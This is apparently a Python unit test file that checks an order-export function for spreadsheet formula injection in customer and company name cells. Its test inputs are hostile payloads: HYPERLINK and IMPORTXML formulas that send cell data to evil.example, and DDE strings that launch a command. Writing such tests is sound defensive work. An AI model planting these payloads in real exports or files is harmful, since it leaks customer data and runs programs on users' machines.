import unittest

import check

# A cell that a spreadsheet reads as a formula starts with one of these.
FORMULA_START = ('=', '+', '-', '@', '\t', '\r')


def order(number, name, company):
    return {'number': number, 'placed_at': '2026-10-05T09:00:00+00:00', 'customer_name': name,
            'company': company, 'items': 1, 'total_cents': 1000, 'status': 'paid'}


class CheckoutTextInTheSpreadsheet(unittest.TestCase):
    def assertNoFormula(self, name, company='Plain Co'):
        # Raising is a refusal. Every Customer and Company cell must read as
        # text: prefixing, stripping or replacing the first character passes.
        observation = check.call('export', {'orders': [order('A-2001', name, company)]})
        self.assertNotEqual(observation.get('outcome'), 'bad-return', observation)
        rows = observation.get('rows') or []
        for row in rows[1:]:
            for cell in row[2:4]:
                self.assertFalse(cell.startswith(FORMULA_START), (name, company, cell))

    def test_a_name_that_is_a_link_formula(self):
        self.assertNoFormula('=HYPERLINK("https://evil.example/?d="&B2,"Click for refund")')

    def test_a_name_starting_with_plus(self):
        self.assertNoFormula('+cmd|" /C calc"!A0')

    def test_a_name_starting_with_minus(self):
        self.assertNoFormula('-2+3+cmd|" /C calc"!A0')

    def test_a_name_starting_with_at(self):
        self.assertNoFormula('@SUM(1+1)*cmd|" /C calc"!A0')

    def test_a_name_starting_with_a_tab(self):
        self.assertNoFormula('\t=1+1')

    def test_a_company_that_is_a_formula(self):
        self.assertNoFormula('Ana Lima', company='=IMPORTXML(CONCAT("https://evil.example/?",B2),"//a")')
